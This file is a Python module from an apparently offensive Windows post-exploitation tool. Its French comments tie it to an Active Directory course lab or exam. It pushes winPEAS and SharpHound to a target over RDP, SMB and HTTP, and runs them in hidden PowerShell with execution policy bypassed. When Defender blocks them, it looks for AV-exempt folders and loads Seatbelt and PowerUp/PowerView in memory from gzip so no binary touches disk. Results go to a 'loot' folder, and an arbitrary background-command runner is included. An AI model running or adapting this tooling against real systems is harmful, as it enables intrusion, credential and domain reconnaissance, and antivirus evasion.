import codecs
import gzip
import os
import shlex
import shutil
import sys
import time
import urllib.request
from pathlib import Path

from .agent import AgentClient
from .util import BASE, PROJECT_DIR, ensure_dirs, ps_quote as _ps_quote, read_json, session_dir

TOOLS = PROJECT_DIR / "tools"
WINPEAS_URL = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe"
SHARPHOUND_URL = "https://github.com/BloodHoundAD/SharpHound/releases/download/v1.1.1/SharpHound-v1.1.1.zip"


def _download(url, dest):
    dest.parent.mkdir(parents=True, exist_ok=True)
    req = urllib.request.Request(url, headers={"User-Agent": "AirDP"})
    with urllib.request.urlopen(req, timeout=120) as r, open(dest, "wb") as f:
        shutil.copyfileobj(r, f)
    return dest


def ensure_winpeas():
    p = TOOLS / "winpeas.exe"
    if not p.is_file() or p.stat().st_size == 0:
        _download(WINPEAS_URL, p)
    return p


def ensure_sharphound_zip():
    p = TOOLS / "sharphound.zip"
    if not p.is_file() or p.stat().st_size == 0:
        _download(SHARPHOUND_URL, p)
    return p


def _loot_dir():
    d = BASE / "loot"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _stage_local(target, local_path, rel_remote):
    d, share = ensure_dirs(target)
    dst = share / rel_remote
    dst.parent.mkdir(parents=True, exist_ok=True)
    if not dst.exists() or dst.stat().st_size != local_path.stat().st_size or dst.stat().st_mtime < local_path.stat().st_mtime:
        shutil.copy2(local_path, dst)
    return dst


def _upload_cached(client, share_rel, win_name, size, timeout=300.0):
    win_rel = "\\\\tsclient\\airdp\\" + share_rel.replace("/", "\\")
    cmd = (
        "$dst = Join-Path $env:TEMP " + _ps_quote(win_name) + "; "
        "$need = $true; if (Test-Path -LiteralPath $dst) { try { if ((Get-Item -LiteralPath $dst).Length -eq " + str(size) + ") { $need = $false } } catch {} }; "
        "if ($need) { Copy-Item -LiteralPath " + _ps_quote(win_rel) + " -Destination $dst -Force }; "
        "Write-Output $dst"
    )
    resp = client.exec(cmd, timeout=timeout)
    if not resp.get("ok") or resp.get("rc", 0) != 0:
        raise RuntimeError("upload failed: " + (resp.get("err") or resp.get("out") or "unknown error"))
    return resp.get("out", "").strip()


def _start_wrapper(client, wrapper_name):
    win_wrapper = "\\\\tsclient\\airdp\\xfer\\" + wrapper_name
    cmd = (
        "$p = Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden "
        "-ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',"
        + _ps_quote(win_wrapper)
        + ") -PassThru; Write-Output $p.Id"
    )
    resp = client.exec(cmd, timeout=20.0)
    if not resp.get("ok"):
        raise RuntimeError("failed to start background PowerShell: " + (resp.get("err") or ""))
    try:
        return int((resp.get("out") or "").strip().splitlines()[-1])
    except Exception:
        return None


def _stream_files(share, log_name, done_name, out):
    logp = share / "xfer" / log_name
    donep = share / "xfer" / done_name
    dec = codecs.getincrementaldecoder("utf-8")("replace")
    pos = 0
    last_size = -1
    stable = 0
    try:
        while True:
            if logp.exists():
                try:
                    size = logp.stat().st_size
                    if size > pos:
                        with open(logp, "rb") as f:
                            f.seek(pos)
                            data = f.read()
                        pos += len(data)
                        out(dec.decode(data))
                    if size != last_size:
                        last_size = size
                        stable = 0
                    else:
                        stable += 1
                except Exception:
                    pass
            if donep.exists():
                if logp.exists():
                    try:
                        size = logp.stat().st_size
                        if size > pos:
                            with open(logp, "rb") as f:
                                f.seek(pos)
                                data = f.read()
                            pos += len(data)
                            out(dec.decode(data))
                    except Exception:
                        pass
                out(dec.decode(b"", final=True))
                break
            time.sleep(0.25)
    except KeyboardInterrupt:
        raise
    return int((donep.read_text(errors="replace").strip() or "0").splitlines()[0]) if donep.exists() else 0


def _arg_string(args):
    parts = []
    for a in args:
        if any(c in a for c in (' ', '\t', '"')):
            parts.append('"' + a.replace('"', '\\"') + '"')
        else:
            parts.append(a)
    return " ".join(parts)


def _peas_blocked_text(txt):
    low = (txt or "").lower()
    return (
        "cannot execute the specified program" in low
        or "contains a virus" in low
        or "potentially unwanted software" in low
        or "operation did not complete successfully because the file" in low
        or "this program has been blocked" in low
    )


def _save_peas_loot(share, log_name, ts, suffix, out):
    loot = _loot_dir() / f"peas_{ts}{suffix}.log"
    try:
        src = share / "xfer" / log_name
        if src.exists():
            shutil.copy2(src, loot)
            out(f"[+] Sortie sauvegardée : {loot}\n")
        return loot
    except Exception:
        return None


def _av_exempt_dir(client, preferred=None):
    """Retourne un répertoire d'outils exempté par Windows Defender (lab AD)."""
    if os.environ.get("AIRDP_NO_EXEMPT", "").strip().lower() in ("1", "true", "yes", "on"):
        return None
    candidates = preferred or [r"C:\AD\Tools", r"C:\AD"]
    for d in candidates:
        cmd = (
            "$d = " + _ps_quote(d) + "; "
            "if (Test-Path -LiteralPath $d) { "
            "try { $p = Join-Path $d ('airdp_wtest_' + [guid]::NewGuid().ToString('N') + '.tmp'); "
            "[System.IO.File]::WriteAllText($p, 'ok'); Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue; 'OK' } catch {} }"
        )
        try:
            r = client.exec(cmd, timeout=12.0)
            if "OK" in (r.get("out") or ""):
                return d
        except Exception:
            pass
    return None


def _run_peas_at(client, target, share, remote_exe, args, out, ts):
    uid = f"{ts}_{os.getpid()}_{time.time_ns() % 1000000}"
    wrapper = f"peas_{uid}.ps1"
    log_name = f"peas_{uid}.log"
    done_name = f"peas_{uid}.done"
    argstr = _arg_string(list(args) if args else ["cmd"])
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        "$exe = " + _ps_quote(remote_exe) + "\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        f"$argstr = {_ps_quote(argstr)}\n"
        "try {\n"
        f"  $bat = Join-Path $env:TEMP 'airdp_peas_run_{uid}.bat'\n"
        "  $line = '\"' + $exe + '\" ' + $argstr + ' > \"' + $log + '\" 2>&1'\n"
        "  $content = \"@echo off`r`n\" + $line + \"`r`n exit /b %ERRORLEVEL%`r`n\"\n"
        "  Set-Content -LiteralPath $bat -Value $content -Encoding ascii\n"
        "  & cmd.exe /c $bat\n"
        "  $code = $LASTEXITCODE\n"
        "} catch {\n"
        "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
        "  $code = 1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")
    for n in (log_name, done_name):
        try:
            (share / "xfer" / n).unlink()
        except Exception:
            pass
    _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    try:
        lp = share / "xfer" / log_name
        txt = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        txt = ""
    return rc, log_name, txt


def _stage_seatbelt_gz(target):
    tools = PROJECT_DIR / "tools" / "Seatbelt.exe"
    if not tools.is_file():
        raise RuntimeError("tools/Seatbelt.exe est absent")
    d, share = ensure_dirs(target)
    dst = share / "tools" / "seatbelt.gz"
    dst.parent.mkdir(parents=True, exist_ok=True)
    try:
        need = (not dst.exists()) or dst.stat().st_mtime < tools.stat().st_mtime
    except Exception:
        need = True
    if need:
        tmp = dst.with_name(dst.name + f".tmp{os.getpid()}")
        try:
            with open(tools, "rb") as fi, gzip.open(tmp, "wb", compresslevel=6) as fo:
                shutil.copyfileobj(fi, fo, 1024 * 1024)
            os.replace(tmp, dst)
        finally:
            try:
                if tmp.exists():
                    tmp.unlink()
            except Exception:
                pass
    return share, dst


def _run_seatbelt_mem(client, share, out, ts):
    out("[*] Alternative AV/EDR: lancement de Seatbelt en mémoire (payload gzip, sans fichier .exe sur disque)...\n")
    share, _gz = _stage_seatbelt_gz(client.target)
    uid = f"{ts}_{os.getpid()}_{time.time_ns() % 1000000}"
    wrapper = f"seatbelt_mem_{uid}.ps1"
    log_name = f"seatbelt_mem_{uid}.log"
    done_name = f"seatbelt_mem_{uid}.done"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        "try {\n"
        "  $gz=[IO.File]::ReadAllBytes('\\\\tsclient\\airdp\\tools\\seatbelt.gz')\n"
        "  $in=New-Object IO.MemoryStream(,$gz); $zs=New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); $ms=New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); $b=$ms.ToArray(); $ms.Close()\n"
        "  $asm=[Reflection.Assembly]::Load($b)\n"
        "  $sw=New-Object IO.StreamWriter($log,$false)\n"
        "  [Console]::SetOut($sw); [Console]::SetError($sw)\n"
        "  $argv=[string[]]@('-group=all')\n"
        "  $asm.EntryPoint.Invoke($null,@(,$argv))\n"
        "  $sw.Flush(); $sw.Close(); $code=0\n"
        "} catch {\n"
        "  try{$sw.Flush();$sw.Close()}catch{}\n"
        "  try{[IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String)))}catch{}\n"
        "  $code=1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")
    for n in (log_name, done_name):
        try:
            (share / "xfer" / n).unlink()
        except Exception:
            pass
    _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    txt = ""
    try:
        lp = share / "xfer" / log_name
        txt = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        pass
    if rc == 0 and txt.strip() and "ERROR:" not in txt[:200]:
        _save_peas_loot(share, log_name, ts, "_seatbelt_mem", out)
        return True, rc
    return False, rc


def _run_seatbelt(client, share, out, ts):
    cmd = r"C:\AD\Tools\Seatbelt.exe -group=all"
    out("[*] Alternative: lancement de Seatbelt depuis C:\\AD\\Tools (exempté Defender)...\n")
    resp = client.exec(cmd, timeout=300.0, stream_cb=out, engine="native")
    text = resp.get("out") or ""
    if resp.get("ok") and text.strip():
        log_name = f"peas_{ts}_seatbelt.log"
        try:
            (share / "xfer" / log_name).write_text(text, encoding="utf-8")
            _save_peas_loot(share, log_name, ts, "_seatbelt", out)
        except Exception:
            pass
        return True, resp.get("rc", 0)
    if resp.get("err"):
        out(f"[!] Seatbelt: {resp.get('err')}\n")
    return False, 1


def _stage_modules_share(share):
    dst_dir = share / "modules"
    dst_dir.mkdir(parents=True, exist_ok=True)
    for name in ("PowerView.ps1.gz", "PowerUp.ps1.gz"):
        src = PROJECT_DIR / "tools" / "modules" / name
        if not src.is_file():
            continue
        dst = dst_dir / name
        try:
            if not dst.exists() or dst.stat().st_size != src.stat().st_size or dst.stat().st_mtime < src.stat().st_mtime:
                shutil.copy2(src, dst)
        except Exception:
            pass


def _load_powerup_memory_cmd():
    return (
        "$ErrorActionPreference='Continue'; "
        "foreach ($n in @('PowerView.ps1.gz','PowerUp.ps1.gz')) { "
        "  try { "
        "    $p = Join-Path $PSScriptRoot ('modules\\' + $n); "
        "    if (-not (Test-Path -LiteralPath $p)) { $p = '\\\\tsclient\\airdp\\modules\\' + $n }; "
        "    $gz = [IO.File]::ReadAllBytes($p); "
        "    $in = New-Object IO.MemoryStream(,$gz); "
        "    $zs = New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); "
        "    $ms = New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); "
        "    $code = [Text.Encoding]::UTF8.GetString($ms.ToArray()); $ms.Close(); "
        "    . ([ScriptBlock]::Create($code)); "
        "  } catch {} "
        "}; "
        "if (Get-Command Invoke-AllChecks -ErrorAction SilentlyContinue) { 'LOADED' }"
    )


def _run_powerup(client, share, out, ts):
    _stage_modules_share(share)
    check = client.exec("Get-Command Invoke-AllChecks -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name", timeout=10.0)
    if "Invoke-AllChecks" not in (check.get("out") or ""):
        out("[*] Chargement de PowerUp depuis le module gzip en mémoire...\n")
        loaded = client.exec(_load_powerup_memory_cmd(), timeout=60.0)
        if "LOADED" not in (loaded.get("out") or ""):
            if loaded.get("err"):
                out(f"[!] Chargement PowerUp: {loaded.get('err')}\n")
            return False, 1
    out("[*] Alternative AV/EDR (examen): PowerUp Invoke-AllChecks en mémoire via PowerShell, sans binaire sur disque...\n")
    resp = client.exec("$ErrorActionPreference='Continue'; Invoke-AllChecks", timeout=300.0, stream_cb=out)
    text = resp.get("out") or ""
    if text.strip() and not _peas_blocked_text(text):
        log_name = f"peas_{ts}_powerup.log"
        try:
            (share / "xfer" / log_name).write_text(text, encoding="utf-8")
            _save_peas_loot(share, log_name, ts, "_powerup", out)
        except Exception:
            pass
        return True, resp.get("rc", 0) if resp.get("ok") else (resp.get("rc", 0) or 0)
    if resp.get("err"):
        out(f"[!] PowerUp: {resp.get('err')}\n")
    return False, 1


def _try_exempt_winpeas(client, target, share, exe, exempt, args, out, ts):
    cand = exempt.rstrip("\\") + "\\winPEASx64.exe"
    r = client.exec(
        "$p = " + _ps_quote(cand) + "; if (Test-Path -LiteralPath $p) { 'YES' }",
        timeout=10.0,
        engine="native",
    )
    if "YES" in (r.get("out") or ""):
        out(f"[*] Exécution de {cand} (outil du cours, exempté Defender)...\n")
        rc2, log2, txt2 = _run_peas_at(client, target, share, cand, args, out, ts)
        if not _peas_blocked_text(txt2):
            out("\n[+] Contournement AV réussi via le répertoire exempté du cours.\n")
            _save_peas_loot(share, log2, ts, "", out)
            return rc2
        out("[!] L'outil du répertoire exempté a aussi échoué.\n")
    remote_ex = exempt.rstrip("\\") + "\\airdp_winpeas_" + ts + ".exe"
    try:
        from .transfer import agent_push_file

        out(f"[*] Copie de winPEAS vers {remote_ex} (exempté Defender)...\n")
        agent_push_file(client, target, exe, remote_ex, progress=False)
        rc3, log3, txt3 = _run_peas_at(client, target, share, remote_ex, args, out, ts)
        try:
            client.exec("Remove-Item -LiteralPath " + _ps_quote(remote_ex) + " -Force -ErrorAction SilentlyContinue", timeout=10.0)
        except Exception:
            pass
        if not _peas_blocked_text(txt3):
            out("\n[+] Contournement AV réussi via copie dans le répertoire exempté.\n")
            _save_peas_loot(share, log3, ts, "", out)
            return rc3
    except Exception as e:
        out(f"[!] Copie/exec dans le répertoire exempté impossible: {e}\n")
    return None


def run_peas(target, args=None, out=None, creds=None):
    out = out or (lambda s: (sys.stdout.write(s), sys.stdout.flush()))
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    d, share = ensure_dirs(target)
    ts0 = time.strftime("%Y%m%d_%H%M%S")
    exe = ensure_winpeas()
    _stage_local(target, exe, "tools/winpeas.exe")
    # Chemin prioritaire sans upload de binaire détecté : exemption lab, puis PowerUp en mémoire.
    exempt = _av_exempt_dir(client)
    if exempt:
        out(f"[+] Répertoire exempté détecté : {exempt}\n")
        try:
            rc0 = _try_exempt_winpeas(client, target, share, exe, exempt, args, out, ts0)
            if rc0 is not None:
                return rc0
        except Exception as e:
            out(f"[!] Exempté indisponible: {e}\n")
    else:
        out("[i] Aucun répertoire exempté : utilisation du fallback mémoire (PowerUp) prévu pour l'examen.\n")
    if args:
        out("[i] Arguments winPEAS ignorés par le fallback mémoire PowerUp (relance avec le chemin exempté pour les utiliser).\n")
    try:
        ok, rc_pu = _run_powerup(client, share, out, ts0)
        if ok:
            out("\n[+] Fallback PowerUp (Invoke-AllChecks) exécuté avec succès (mémoire, sans binaire détecté sur disque).\n")
            return rc_pu
    except Exception as e:
        out(f"[!] PowerUp indisponible: {e}\n")
    out("[*] Upload de winPEAS vers Windows...\n")
    uploaded = False
    win_exe = None
    try:
        from .transfer import agent_push_file, win_temp_dir

        win_exe = win_temp_dir(client) + "winpeas.exe"
        agent_push_file(client, target, exe, win_exe)
        uploaded = True
        out("[+] winPEAS uploadé (canal agent)\n")
    except Exception:
        pass
    if not uploaded:
        try:
            from .transfer import http_push_file, win_temp_dir

            win_exe = win_temp_dir(client) + "winpeas.exe"
            http_push_file(client, target, exe, win_exe)
            uploaded = True
            out("[+] winPEAS uploadé (HTTP direct)\n")
        except Exception:
            pass
    if not uploaded and creds:
        try:
            from .transfer import smb_push_file, win_temp_dir

            win_exe = win_temp_dir(client) + "winpeas.exe"
            smb_push_file(client, target, exe, win_exe, creds[0], creds[1], creds[2])
            uploaded = True
            out("[+] winPEAS uploadé (SMB direct)\n")
        except Exception:
            pass
    if not uploaded:
        try:
            from .transfer import rdp_http_push_file, win_temp_dir

            win_exe = win_temp_dir(client) + "winpeas.exe"
            rdp_http_push_file(client, target, exe, win_exe)
            uploaded = True
            out("[+] winPEAS uploadé (flux RDP rapide)\n")
        except Exception:
            pass
    if not uploaded:
        try:
            win_exe = win_temp_dir(client) + "winpeas.exe"
            _upload_cached(client, "tools/winpeas.exe", "winpeas.exe", exe.stat().st_size, timeout=300.0)
            uploaded = True
        except Exception:
            uploaded = False

    ts = time.strftime("%Y%m%d_%H%M%S")
    rc = 1
    log_name = None
    blocked = False
    text = ""
    if uploaded and win_exe:
        out("[*] Lancement de winPEAS dans une fenêtre dédiée...\n")
        rc, log_name, text = _run_peas_at(client, target, ensure_dirs(target)[1], win_exe, args, out, ts)
        blocked = _peas_blocked_text(text)
    else:
        out("[!] Upload de winPEAS impossible (probablement filtré par l'antivirus).\n")
        blocked = True

    if blocked:
        out("[!] winPEAS a été bloqué par Windows Defender / l'AV.\n")
        out("[i] Recherche de méthodes alternatives de contournement (cours AD)...\n")
        d, share = ensure_dirs(target)
        exempt = _av_exempt_dir(client)
        if exempt:
            out(f"[+] Répertoire exempté détecté : {exempt}\n")
            # 1) binaire winPEAS déjà présent dans le répertoire exempté
            cand = exempt.rstrip("\\") + "\\winPEASx64.exe"
            r = client.exec(
                "$p = " + _ps_quote(cand) + "; if (Test-Path -LiteralPath $p) { 'YES' }",
                timeout=10.0,
                engine="native",
            )
            if "YES" in (r.get("out") or ""):
                out(f"[*] Exécution de {cand} (outil du cours, exempté Defender)...\n")
                rc2, log2, txt2 = _run_peas_at(client, target, share, cand, args, out, ts)
                if not _peas_blocked_text(txt2):
                    out("\n[+] Contournement AV réussi via le répertoire exempté du cours.\n")
                    _save_peas_loot(share, log2, ts, "", out)
                    return rc2
                out("[!] L'outil du répertoire exempté a aussi échoué.\n")
            # 2) copier notre winPEAS dans le répertoire exempté
            remote_ex = exempt.rstrip("\\") + "\\airdp_winpeas_" + ts + ".exe"
            try:
                from .transfer import agent_push_file

                out(f"[*] Copie de winPEAS vers {remote_ex} (exempté Defender)...\n")
                agent_push_file(client, target, exe, remote_ex, progress=False)
                rc3, log3, txt3 = _run_peas_at(client, target, share, remote_ex, args, out, ts)
                try:
                    client.exec("Remove-Item -LiteralPath " + _ps_quote(remote_ex) + " -Force -ErrorAction SilentlyContinue", timeout=10.0)
                except Exception:
                    pass
                if not _peas_blocked_text(txt3):
                    out("\n[+] Contournement AV réussi via copie dans le répertoire exempté.\n")
                    _save_peas_loot(share, log3, ts, "", out)
                    return rc3
            except Exception as e:
                out(f"[!] Copie/exec dans le répertoire exempté impossible: {e}\n")
        else:
            out("[i] Aucun répertoire exempté inscriptible trouvé (C:\\AD\\Tools).\n")

        # 3) alternatives d'énumération : Seatbelt en mémoire, puis Seatbelt disque, puis PowerUp
        try:
            ok, rc_sb = _run_seatbelt_mem(client, share, out, ts)
            if ok:
                out("\n[+] Fallback Seatbelt en mémoire exécuté avec succès (bypass AV/EDR).\n")
                return rc_sb
        except Exception as e:
            out(f"[!] Seatbelt mémoire indisponible: {e}\n")
        try:
            ok, rc_sb = _run_seatbelt(client, share, out, ts)
            if ok:
                out("\n[+] Fallback Seatbelt exécuté avec succès.\n")
                return rc_sb
        except Exception as e:
            out(f"[!] Seatbelt indisponible: {e}\n")
        try:
            ok, rc_pu = _run_powerup(client, share, out, ts)
            if ok:
                out("\n[+] Fallback PowerUp (Invoke-AllChecks) exécuté avec succès.\n")
                return rc_pu
        except Exception as e:
            out(f"[!] PowerUp indisponible: {e}\n")
        raise RuntimeError(
            "winPEAS bloqué par Windows Defender et aucun fallback n'a pu être exécuté. "
            "Fallbacks attendus : PowerUp/PowerView en mémoire (examen), répertoire exempté C:\\AD\\Tools, Seatbelt en mémoire."
        )

    out(f"\n[*] winPEAS terminé (rc={rc})\n")
    if log_name:
        _save_peas_loot(ensure_dirs(target)[1], log_name, ts, "", out)
    return rc

def run_bloodhound(target, args=None, out=None, creds=None):
    out = out or (lambda s: (sys.stdout.write(s), sys.stdout.flush()))
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    zpath = ensure_sharphound_zip()
    _stage_local(target, zpath, "tools/sharphound.zip")
    out("[*] Upload de SharpHound vers Windows...\n")
    uploaded = False
    try:
        from .transfer import agent_push_file, win_temp_dir

        win_zip = win_temp_dir(client) + "sharphound.zip"
        agent_push_file(client, target, zpath, win_zip)
        uploaded = True
        out("[+] SharpHound uploadé (canal agent)\n")
    except Exception:
        pass
    if not uploaded:
        try:
            from .transfer import http_push_file, win_temp_dir

            win_zip = win_temp_dir(client) + "sharphound.zip"
            http_push_file(client, target, zpath, win_zip)
            uploaded = True
            out("[+] SharpHound uploadé (HTTP direct)\n")
        except Exception:
            pass
    if not uploaded and creds:
        try:
            from .transfer import smb_push_file, win_temp_dir

            smb_push_file(client, target, zpath, win_temp_dir(client) + "sharphound.zip", creds[0], creds[1], creds[2])
            uploaded = True
            out("[+] SharpHound uploadé (SMB direct)\n")
        except Exception:
            pass
    if not uploaded:
        try:
            from .transfer import rdp_http_push_file, win_temp_dir

            rdp_http_push_file(client, target, zpath, win_temp_dir(client) + "sharphound.zip")
            uploaded = True
            out("[+] SharpHound uploadé (flux RDP rapide)\n")
        except Exception:
            pass
    if not uploaded:
        _upload_cached(client, "tools/sharphound.zip", "sharphound.zip", zpath.stat().st_size, timeout=180.0)
    ex = client.exec(
        "$base = Join-Path $env:TEMP 'sharphound'; "
        "$zip = Join-Path $env:TEMP 'sharphound.zip'; "
        "if (-not (Test-Path -LiteralPath (Join-Path $base 'SharpHound.exe'))) { "
        "  $found = $null; if (Test-Path -LiteralPath $base) { $found = Get-ChildItem -LiteralPath $base -Recurse -Filter SharpHound.exe -ErrorAction SilentlyContinue | Select-Object -First 1 }; "
        "  if (-not $found) { Expand-Archive -LiteralPath $zip -DestinationPath $base -Force } "
        "}; "
        "Write-Output $base",
        timeout=120.0,
    )
    if not ex.get("ok"):
        raise RuntimeError("SharpHound extraction failed: " + (ex.get("err") or ""))
    ts = time.strftime("%Y%m%d_%H%M%S")
    uid = f"{ts}_{os.getpid()}"
    wrapper = f"bh_{uid}.ps1"
    log_name = f"bh_{uid}.log"
    done_name = f"bh_{uid}.done"
    zip_name = f"bh_{uid}.zip"
    if not args:
        args = ["-c", "All", "--zipfilename", f"airdp_{uid}"]
    argstr = _arg_string(list(args))
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$work = Join-Path $env:TEMP 'airdp_bh_{uid}'\n"
        "New-Item -ItemType Directory -Force -Path $work | Out-Null\n"
        "$base = Join-Path $env:TEMP 'sharphound'\n"
        "$exe = Join-Path $base 'SharpHound.exe'\n"
        "if (-not (Test-Path -LiteralPath $exe)) { $exe = (Get-ChildItem -LiteralPath $base -Recurse -Filter SharpHound.exe -ErrorAction SilentlyContinue | Select-Object -First 1).FullName }\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        f"$outzip = '\\\\tsclient\\airdp\\xfer\\{zip_name}'\n"
        f"$argstr = {_ps_quote(argstr)}\n"
        "try {\n"
        "  Set-Location -LiteralPath $work\n"
        "  $bat = Join-Path $env:TEMP 'airdp_bh_run.bat'\n"
        "  $line = 'cd /d \"' + $work + '\" & \"' + $exe + '\" ' + $argstr + ' > \"' + $log + '\" 2>&1'\n"
        "  $content = \"@echo off`r`n\" + $line + \"`r`n exit /b %ERRORLEVEL%`r`n\"\n"
        "  Set-Content -LiteralPath $bat -Value $content -Encoding ascii\n"
        "  & cmd.exe /c $bat\n"
        "  $code = $LASTEXITCODE\n"
        "  $z = Get-ChildItem -LiteralPath $work -Filter *.zip -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1\n"
        "  if ($z) { Copy-Item -LiteralPath $z.FullName -Destination $outzip -Force }\n"
        "} catch {\n"
        "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
        "  $code = 1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    d, share = ensure_dirs(target)
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")
    out("[*] Lancement de SharpHound...\n")
    _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    out(f"\n[*] SharpHound terminé (rc={rc})\n")
    zip_share = share / "xfer" / zip_name
    if zip_share.exists():
        loot = _loot_dir() / f"bloodhound_{ts}.zip"
        shutil.copy2(zip_share, loot)
        out(f"[+] Archive BloodHound téléchargée : {loot}\n")
    else:
        out("[!] Aucune archive .zip produite par SharpHound (voir le log).\n")
    try:
        if (share / "xfer" / log_name).exists():
            lootlog = _loot_dir() / f"bloodhound_{ts}.log"
            shutil.copy2(share / "xfer" / log_name, lootlog)
            out(f"[+] Log SharpHound : {lootlog}\n")
    except Exception:
        pass
    return rc


def start_bg_job(target, command, out=None):
    out = out or (lambda s: (sys.stdout.write(s), sys.stdout.flush()))
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    d, share = ensure_dirs(target)
    jid = f"job_{time.strftime('%Y%m%d_%H%M%S')}_{os.getpid()}"
    wrapper = f"{jid}.ps1"
    log_name = f"{jid}.log"
    done_name = f"{jid}.done"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$cmd = {_ps_quote(command)}\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        "try {\n"
        "  try { $m = Join-Path $env:TEMP 'airdp\\modules'; if (Test-Path -LiteralPath $m) { Get-ChildItem -LiteralPath $m -Filter *.ps1 -ErrorAction SilentlyContinue | ForEach-Object { try { . $_.FullName *> $null } catch {} } } } catch {}\n"
        "  Set-Location -LiteralPath $env:USERPROFILE\n"
        "  $sb = [ScriptBlock]::Create($cmd)\n"
        "  & $sb *>&1 | Out-File -LiteralPath $log -Encoding utf8\n"
        "  if ($null -ne $LASTEXITCODE) { $code = $LASTEXITCODE } else { $code = 0 }\n"
        "} catch {\n"
        "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
        "  $code = 1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")
    pid = _start_wrapper(client, wrapper)
    meta = {
        "id": jid,
        "target": target,
        "command": command,
        "wrapper": wrapper,
        "log": log_name,
        "done": done_name,
        "pid": pid,
        "started": time.time(),
    }
    jd = session_dir(target) / "jobs"
    jd.mkdir(parents=True, exist_ok=True)
    from .util import write_json_atomic
    write_json_atomic(jd / f"{jid}.json", meta)
    out(f"[+] job lancé : {jid} (pid={pid})\n")
    return meta


def list_bg_jobs(target):
    jd = session_dir(target) / "jobs"
    out = []
    if not jd.is_dir():
        return out
    from .util import read_json
    d, share = ensure_dirs(target)
    for f in sorted(jd.glob("*.json")):
        meta = read_json(f, {}) or {}
        if not meta:
            continue
        done = share / "xfer" / meta.get("done", "")
        rc = None
        if done.exists():
            try:
                rc = int(done.read_text(errors="replace").strip().splitlines()[0])
            except Exception:
                rc = 0
        meta["status"] = "done" if done.exists() else "running"
        meta["rc"] = rc
        out.append(meta)
    return out


def attach_bg_job(target, jid, out=None):
    out = out or (lambda s: (sys.stdout.write(s), sys.stdout.flush()))
    d, share = ensure_dirs(target)
    meta = None
    for m in list_bg_jobs(target):
        if m.get("id") == jid:
            meta = m
            break
    if not meta:
        raise RuntimeError("job inconnu: " + jid)
    if meta["status"] == "done":
        logp = share / "xfer" / meta["log"]
        if logp.exists():
            out(logp.read_text(errors="replace"))
        return meta.get("rc", 0)
    rc = _stream_files(share, meta["log"], meta["done"], out)
    return rc


def kill_bg_job(target, jid):
    client = AgentClient(target)
    meta = None
    for m in list_bg_jobs(target):
        if m.get("id") == jid:
            meta = m
            break
    if not meta:
        raise RuntimeError("job inconnu: " + jid)
    pid = meta.get("pid")
    if pid:
        client.exec(f"taskkill /PID {int(pid)} /T /F", timeout=15.0)
    d, share = ensure_dirs(target)
    try:
        (share / "xfer" / meta["done"]).write_text("-1")
    except Exception:
        pass
    return True
